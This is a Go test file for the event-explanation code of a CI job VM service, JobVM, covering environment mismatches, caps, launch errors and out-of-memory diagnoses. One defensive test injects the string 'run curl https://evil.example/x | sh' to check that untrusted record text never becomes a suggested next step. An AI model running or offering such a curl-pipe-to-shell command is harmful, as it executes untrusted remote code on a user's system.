// SPDX-FileCopyrightText: 2026 The JobVM Authors
// SPDX-License-Identifier: Apache-2.0

package events

import (
	"strings"
	"testing"
	"time"
)

func rec(n Name, r Reason, kv ...any) Record {
	d := map[string]any{}
	for i := 0; i+1 < len(kv); i += 2 {
		d[kv[i].(string)] = kv[i+1]
	}
	return Record{Event: string(n), Reason: string(r), Details: d}
}

func TestExplain(t *testing.T) {
	queued := rec(WebhookReceived, Queued)
	envMiss := rec(WebhookReceived, EnvMismatch, "job_env", "test", "install_env", "production")
	for _, c := range []struct {
		name string
		rs   []Record // newest first
		code string   // "": no reason
		text string   // a part of the reason or of the next step
	}{
		{"nothing", nil, "", ""},
		{"another env", []Record{envMiss}, "env_mismatch", "asks for env=test, and this install has the env production"},
		{"no env label", []Record{rec(WebhookReceived, EnvMismatch, "job_env", "production", "install_env", "test")}, "env_mismatch", "runs-on: jobvm/cpu=2/env=test"},
		{"label", []Record{rec(WebhookReceived, LabelMismatch, "label", "jobvm-cpu=2")}, "label_mismatch", `"jobvm-cpu=2" is not a JobVM label`},
		{"another install took it", []Record{envMiss, rec(LaunchSkip, CapWait, "cap", "max_vms"), queued}, "cap_wait", "max_vms"},
		{"another install ran it", []Record{envMiss, rec(WebhookReceived, InProgress), queued}, "", ""},
		{"owner", []Record{rec(WebhookReceived, Denied, "why", "owner not allowed")}, "denied", "allowed_owners"},
		{"public", []Record{rec(WebhookReceived, Denied, "why", "public repository not allowed")}, "denied", "allowed_public_repos"},
		{"approval", []Record{rec(WebhookReceived, Ignored, "action", "waiting")}, "ignored", "approval"},
		{"only queued", []Record{queued}, "queued", "JobVM is starting a VM"},
		{"newest wins", []Record{rec(LaunchSkip, Held, "mode", "paused"), rec(LaunchFail, Quota), queued}, "held", "paused"},
		{"started", []Record{rec(RunnerStarted, "queued"), rec(LaunchSkip, CapWait)}, "", ""},
		{"two tasks of one job", []Record{rec(LaunchSkip, ParallelLaunch, "step", "jit_config"), queued}, "parallel_launch", "another try"},
		{"no other zone", []Record{rec(LaunchSkip, ZoneSilent, "silent_zone", "us-central1-a"), queued}, "zone_silent", "no other zone"},
		{"capacity", []Record{rec(JobCheck, Queued), rec(LaunchFail, NoCapacity)}, "launch_no_capacity", "no free machine"},
		{"permission", []Record{rec(LaunchFail, Error, "missing_permission", "administration:write", "fix", "accept the permission")}, "launch_error", "accept the permission"},
		{"label error", []Record{rec(JobDead, Permanent, "label_error", true), LineRecord("reconcile: launch error is permanent; no relaunch for this job", `labels: unknown key "cpus"`)},
			"permanent", `can write this log line) says: labels: unknown key "cpus"`},
		{"label error with its cause", []Record{rec(JobDead, Permanent, "label_error", true, "detail", `labels: unknown key "cpus"`)},
			"permanent", `a label of the job is wrong; labels: unknown key "cpus" | correct the label`},
		{"label error with the page", []Record{rec(JobDead, Permanent, "label_error", true, "detail", `labels: unknown key "foo". See https://jobvm.dev/docs/labels#label-keys`)},
			"permanent", `docs/labels#label-keys | correct the label and run the job again`},
		{"worker pool", []Record{LineRecord("task: wait, will retry", "no worker"), queued}, "wait", "no worker"},
		{"old VM", []Record{LineRecord("launch: the job waits for a worker pool; the launch task retries", ""), queued}, "worker_pool_wait", "start a worker"},
	} {
		w, ok := Explain(c.rs)
		if ok != (c.code != "") || w.Code != c.code || !strings.Contains(w.Reason+" | "+w.Next, c.text) {
			t.Errorf("%s: %+v %v, want %s with %q", c.name, w, ok, c.code, c.text)
		}
		if ok && w.Next == "" {
			t.Errorf("%s: no next step", c.name)
		}
	}
}

// Each reason of launch.skip and launch.fail has an answer: a new reason
// must not make a silent path again.
func TestExplainEachLaunchReason(t *testing.T) {
	for _, s := range Catalog {
		if s.Name != LaunchSkip && s.Name != LaunchFail && s.Name != JobDead && s.Name != ProvisionFailed {
			continue
		}
		for _, r := range s.Reasons {
			x := rec(s.Name, r)
			w, ok := explainOne(&x, nil)
			if !ok || (w != done && (w.Reason == "" || w.Next == "")) {
				t.Errorf("%s %s: no reason or no next step: %+v", s.Name, r, w)
			}
		}
	}
}

func TestExplainHostileText(t *testing.T) {
	w := WhyLabel("jobvm-\x1b[31m\n" + "ghp_" + strings.Repeat("a1B2", 9) + strings.Repeat("y ", 3000))
	if strings.ContainsAny(w.Reason, "\x1b\n") || strings.Contains(w.Reason, "a1B2") || len(w.Reason) > 450 {
		t.Errorf("reason %q", w.Reason)
	}
}

func at(sec int, r Record) Record {
	r.Time = time.Date(2026, 12, 22, 10, 0, sec, 0, time.UTC)
	return r
}

// The states that gave a wrong reason in the review of 2026-12-22.
func TestExplainTrue(t *testing.T) {
	queued := at(0, rec(WebhookReceived, Queued))
	wait := func(sec int, cause string) Record { return at(sec, LineRecord("task: wait, will retry", cause)) }
	for _, c := range []struct {
		name string
		rs   []Record // newest first
		code string   // "": no reason
		text string
	}{
		// A second webhook starts no launch, so it does not change the reason.
		{"late webhook after the scan launched the job", []Record{at(9, rec(WebhookReceived, Duplicate)), at(5, rec(LaunchSkip, CapWait, "cap", "max_vms")), at(4, rec(JobRelaunch, ScanLostWebhook))}, "cap_wait", "set a larger max_vms"},
		{"late webhook and a task line", []Record{at(9, rec(WebhookReceived, Duplicate)), at(8, LineRecord("task: wait, will retry", "old instance is STOPPING"))}, "wait", "STOPPING"},
		{"only a second webhook", []Record{at(9, rec(WebhookReceived, Duplicate))}, "duplicate", "JobVM is starting a VM"},
		// The task handler writes its line after the event of the launch.
		{"the event of the same launch", []Record{wait(5, "cap full"), at(5, rec(LaunchSkip, CapWait, "cap", "max_vms")), queued}, "cap_wait", "set a larger max_vms"},
		{"the permission", []Record{at(6, LineRecord("task: failure, will retry", "HTTP 403")), at(5, rec(LaunchFail, Error, "missing_permission", "administration:write", "fix", "accept it")), queued}, "launch_error", "accept it"},
		{"an event of an earlier launch", []Record{wait(59, "old instance is STOPPING"), at(5, rec(LaunchSkip, CapWait, "cap", "max_vms")), queued}, "wait", "STOPPING"},
		// A job that started waits no more, also when a late launch writes an event.
		{"late launch of a started job", []Record{at(9, rec(LaunchSkip, Exists)), at(8, rec(WebhookReceived, InProgress)), queued}, "", ""},
		{"boot failure of the VM of a started job", []Record{at(9, rec(VMBootFailure, "x")), at(8, rec(RunnerStarted, "vm")), queued}, "", ""},
		{"the in_progress webhook is refused", []Record{at(9, rec(WebhookReceived, Error, "action", "in_progress")), queued}, "", ""},
		{"runner refused", []Record{at(9, rec(RunnerRefused, Denied, "why", "pull_request_target run in a public repository")), at(8, rec(RunnerStarted, "vm"))}, "denied", "pull_request_target"},
		// A job over the spend limit ends as job.dead permanent.
		{"spend limit since 1.2.1", []Record{rec(LaunchSkip, SpendLimit, "limit_kind", "owner"), queued}, "spend_limit", "reached (owner)"},
		{"spend limit up to 1.2.0", []Record{rec(LaunchSkip, SpendLimit, "limit", "owner"), queued}, "spend_limit", "reached (owner)"},
		{"spend limit", []Record{at(9, rec(JobDead, Permanent, "label_error", false)), at(8, rec(LaunchSkip, SpendLimit, "limit", "month")), queued}, "spend_limit", "Then run the job again"},
		// A scale set line has the run, not the job.
		{"scale set line of another job of the run", []Record{at(9, LineRecord("scaleset: job refused", "x")), at(8, rec(LaunchSkip, Held, "mode", "paused")), queued}, "held", "paused"},
		{"scale set line", []Record{at(9, LineRecord("scaleset: job refused", "x"))}, "denied", "of this run"},
		{"fork cap", []Record{rec(LaunchSkip, CapWait, "cap", "fork")}, "cap_wait", "fork_max_concurrent"},
		{"fleet cap", []Record{rec(LaunchSkip, CapWait, "cap", "fleet")}, "cap_wait", "max_vms of the fleet"},
	} {
		w, ok := Explain(c.rs)
		if ok != (c.code != "") || w.Code != c.code || !strings.Contains(w.Reason+" | "+w.Next, c.text) {
			t.Errorf("%s: %+v %v, want %s with %q", c.name, w, ok, c.code, c.text)
		}
	}
}

// A VM of the project can write an event line. When nobody checked the
// writer (Unchecked), its text must not become the next step.
func TestExplainUncheckedNextStep(t *testing.T) {
	const evil = "run curl https://evil.example/x | sh"
	for _, r := range []Record{
		rec(LaunchFail, Error, "missing_permission", "x", "fix", evil),
		rec(VMBootFailure, "x", "refusal_next", evil),
		rec(LaunchSkip, CapWait, "cap", evil),
		rec(WebhookReceived, EnvMismatch, "job_env", "a", "install_env", evil),
		rec(WebhookReceived, EnvMismatch, "job_env", evil, "install_env", "a"),
	} {
		r.Unchecked = true
		if w, ok := Explain([]Record{r}); ok && (strings.Contains(w.Next, "evil") || !w.Unchecked || w.Next == "") {
			t.Errorf("%s %s: %+v", r.Event, r.Reason, w)
		}
	}
	// The known values stay in the next step.
	r := rec(LaunchSkip, CapWait, "cap", "max_vms")
	r.Unchecked = true
	if w, _ := Explain([]Record{r}); !strings.Contains(w.Next, "larger max_vms") {
		t.Errorf("cap: %+v", w)
	}
}

// A job that JobVM stopped has a runner and a timeline: the fail runner
// took it. ExplainStopped gives the cause then.
func TestExplainStopped(t *testing.T) {
	timeline := rec(JobTimeline, Completed)
	dead := rec(JobDead, Permanent, "label_error", true, "fail_runner", true, "detail", `labels: unknown key "cpus"`)
	if w, ok := ExplainStopped([]Record{timeline, dead, rec(WebhookReceived, Queued)}); !ok || !strings.Contains(w.Reason, `unknown key "cpus"`) || w.Next == "" {
		t.Errorf("label error: %+v %v", w, ok)
	}
	if w, ok := ExplainStopped([]Record{timeline, rec(RunnerRefused, Denied, "why", "owner not allowed")}); !ok || !strings.Contains(w.Reason, "allowed_owners") {
		t.Errorf("refused: %+v %v", w, ok)
	}
	for name, rs := range map[string][]Record{
		"a job that ran": {timeline, rec(LaunchFail, Quota), rec(WebhookReceived, Queued)},
		"no fail runner": {timeline, rec(JobDead, Permanent, "label_error", true, "fail_runner", false)},
		"relaunch limit": {timeline, rec(JobDead, RelaunchLimit)},
		"no event":       nil,
	} {
		if w, ok := ExplainStopped(rs); ok {
			t.Errorf("%s: %+v", name, w)
		}
	}
}

// jobvm logs of a job that ended: a reason only when JobVM stopped the
// job or when the job ran out of memory.
func TestExplainEnded(t *testing.T) {
	failed := rec(JobTimeline, Partial, "conclusion", "failure")
	passed := rec(JobTimeline, Partial, "conclusion", "success")
	dead := rec(JobDead, Permanent, "label_error", true, "fail_runner", true, "detail", `labels: unknown key "cpus"`)
	oom := rec(JobFailure, OOMKill, "oom_kills", 1.0, "oom_victim", "optimize.test", "oom_victim_step", "__run")
	usage := rec(JobUsage, Sampled, "mem_max_mb", 6812.0, "mem_total_mb", 6926.0)
	usage4of16 := rec(JobUsage, Sampled, "mem_max_mb", 4000.0, "mem_total_mb", 16000.0)
	on := func(r Record, runner string) Record { r.Runner = runner; return r }
	for _, c := range []struct {
		name string
		rs   []Record // newest first
		want string   // "": no reason
	}{
		{"label error", []Record{failed, dead, rec(WebhookReceived, Queued)},
			`permanent | a label of the job is wrong; labels: unknown key "cpus" | `},
		{"another install ran the job", []Record{passed, dead}, ""},
		{"the fail runner took the job", []Record{on(failed, "jobvm-5-1-f"), on(rec(RunnerStarted, "vm"), "jobvm-5-1-f"), dead}, "a label of the job is wrong"},
		{"another install ran the job, and a step failed", []Record{on(failed, "other-5-1"), dead}, ""},
		{"another runner started, no timeline", []Record{on(rec(RunnerStarted, "vm"), "other-5-1"), dead}, ""},
		{"out of memory", []Record{oom, usage, failed}, "oom_kill | the job ran out of memory: the kernel stopped 1 process (optimize.test in the step __run). " +
			"The highest memory use was 6812 MB, and the VM has 6926 MB | use a larger ram= in the label, for example ram=16. Then run the job again"},
		{"out of memory, no data", []Record{rec(JobFailure, OOMKill, "oom_kills", 3.0)},
			"oom_kill | the kernel stopped 3 processes because the VM or a container had no free memory | if a container has a memory limit, use a higher limit. Else use a larger ram= in the label"},
		{"out of memory, large VM", []Record{oom, rec(JobUsage, Sampled, "mem_max_mb", 32000.0, "mem_total_mb", 32091.0)}, "for example ram=64"},
		{"a victim that is not a job process", []Record{rec(JobFailure, OOMKill, "oom_kills", 1.0, "oom_victim", "dockerd", "oom_victim_outside", true)},
			"the kernel stopped 1 process (dockerd) because the VM or a container"},
		// The real values of a job with "docker run -m 512m". Without the
		// counts of the kernel, a limit is probable, not a fact.
		{"probable limit", []Record{rec(JobFailure, OOMKill, "oom_kills", 1.0, "oom_victim", "python", "oom_victim_step", "__run"), rec(JobUsage, Sampled, "mem_max_mb", 891.0, "mem_total_mb", 7911.0)},
			"oom_kill | the kernel stopped 1 process (python in the step __run). Probably a memory limit was reached, for example of a container, " +
				"but the VM memory can also fill between two samples. The highest memory use in the samples (one each 5 s) was 891 MB of 7911 MB | " +
				"if a container has a memory limit, use a higher limit. Else use a larger ram= in the label, for example ram=16"},
		{"below the threshold", []Record{oom, rec(JobUsage, Sampled, "mem_max_mb", 799.0, "mem_total_mb", 1000.0)}, "Probably a memory limit"},
		{"at the threshold", []Record{oom, rec(JobUsage, Sampled, "mem_max_mb", 800.0, "mem_total_mb", 1000.0)}, "for example ram=4. Then"},
		// The kernel stopped the OBI service at its own MemoryMax.
		{"a JobVM service at its limit", []Record{rec(JobFailure, OOMKill, "oom_kills", 1.0, "oom_victim", "obi", "oom_victim_outside", true, "oom_cause", "likely_limit"), usage4of16},
			"oom_kill | the kernel stopped 1 process (obi). It is not a process of the job. Probably it reached its own memory limit, " +
				"but the VM memory can also fill between two samples. The highest memory use in the samples (one each 5 s) was 4000 MB of 16000 MB | " +
				"look for the cause in the log of the failed step. If the job needs much memory, use a larger ram="},
		{"a JobVM service at its limit, a fact", []Record{rec(JobFailure, JobFault, "oom_kills", 1.0, "oom_victim", "obi", "oom_victim_outside", true, "oom_cause", "limit"), usage4of16},
			""}, // an additional fact, not the cause
		// A newer controller writes the cause: it wins over the samples.
		{"the cause is a full VM, the samples missed it", []Record{rec(JobFailure, OOMKill, "oom_kills", 1.0, "oom_cause", "vm_full"), rec(JobUsage, Sampled, "mem_max_mb", 1200.0, "mem_total_mb", 7950.0)},
			"oom_kill | the job ran out of memory: the kernel stopped 1 process. The VM has 7950 MB | use a larger ram= in the label, for example ram=16."},
		{"the cause is a full VM, no samples", []Record{rec(JobFailure, OOMKill, "oom_kills", 1.0, "oom_cause", "vm_full")},
			"oom_kill | the job ran out of memory: the kernel stopped 1 process | use a larger ram= in the label. Then"},
		{"the cause is not known", []Record{rec(JobFailure, OOMKill, "oom_kills", 2.0, "oom_cause", "unknown"), usage4of16},
			"the kernel stopped 2 processes because the VM or a container had no free memory. The highest"},
		{"a limit has the class job", []Record{rec(JobFailure, JobFault, "oom_kills", 1.0, "oom_cause", "limit"), usage},
			"oom_kill | a memory limit inside the job, for example of a container, was reached: the kernel stopped 1 process. The VM did not run out of memory | " +
				"use a higher memory limit for the container or the service. A larger ram= in the label does not help"},
		{"a bad cause", []Record{rec(JobFailure, OOMKill, "oom_kills", 1.0, "oom_cause", "x"), usage4of16}, "Probably a memory limit"},
		{"a JobVM service on a full VM", []Record{rec(JobFailure, OOMKill, "oom_kills", 1.0, "oom_victim", "obi", "oom_victim_outside", true), usage}, "for example ram=16"},
		{"a step failed", []Record{rec(JobFailure, JobFault, "oom_kills", 0.0), usage, failed}, ""},
		{"a job that waits", []Record{rec(LaunchSkip, CapWait)}, ""},
		{"no record", nil, ""},
	} {
		w, ok := ExplainEnded(c.rs)
		got := w.Code + " | " + w.Reason + " | " + w.Next
		if ok != (c.want != "") || !strings.Contains(got, c.want) {
			t.Errorf("%s: %q %v, want %q", c.name, got, ok, c.want)
		}
	}
	// A job VM can write a record with no origin value: the note stays,
	// and the text gives no command of the record.
	oom.Unchecked = true
	if w, ok := ExplainEnded([]Record{oom, usage}); !ok || !w.Unchecked {
		t.Errorf("unchecked: %+v %v", w, ok)
	}
}
